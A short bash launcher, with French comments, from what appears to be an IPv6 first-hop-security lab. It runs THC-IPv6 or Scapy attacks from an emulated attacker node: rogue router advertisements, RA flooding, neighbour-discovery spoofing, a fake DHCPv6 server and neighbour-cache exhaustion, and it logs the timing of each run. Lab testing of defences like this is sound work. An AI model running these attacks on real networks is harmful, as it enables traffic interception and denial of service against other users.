#!/usr/bin/env bash
# attack.sh <a1..a6> <durée_s> <intensité>  – à lancer DANS le nœud atk :
#   lab/nx atk bash $FHS_ROOT/attacks/attack.sh a1 20 1
# Écrit une ligne JSON dans results/attacks.log.
# TOOL=scapy (défaut, trames maîtrisées et reproductibles) ou TOOL=thc (THC-IPv6).
set -e
ID="$1"; DUR="${2:-20}"; K="${3:-1}"; IF=eth1
ROOT="${FHS_ROOT:-/lab}"; LOG="$ROOT/results/attacks.log"; mkdir -p "$ROOT/results"
if [ "${TOOL:-scapy}" = "thc" ]; then
  t0=$(date +%s.%N)
  case "$ID" in
    a1) timeout "$DUR" atk6-fake_router6 -H "$IF" 2001:db8:dead::/64 || true ;;
    a2) timeout "$DUR" atk6-flood_router6 "$IF" || true ;;
    a3) timeout "$DUR" atk6-parasite6 -R "$IF" || true ;;
    a4) timeout "$DUR" atk6-fake_dhcps6 "$IF" 2001:db8:dead::/64 2001:db8:dead::53 || true ;;
    a5) timeout "$DUR" atk6-ndpexhaust26 -r "$IF" 2001:db8:10:10::/64 || true ;;
    a6) timeout "$DUR" atk6-fake_router6 -H -D "$IF" 2001:db8:dead::/64 || true ;;
  esac
  printf '{"attack":"%s","tool":"thc","start":%s,"end":%s,"duration":%s,"intensity":%s}\n' "$ID" "$t0" "$(date +%s.%N)" "$DUR" "$K" >> "$LOG"
else
  python3 "$ROOT/attacks/fhs_attacks.py" "$ID" --iface "$IF" --duration "$DUR" --intensity "$K" | tail -1 >> "$LOG"
fi
tail -1 "$LOG"
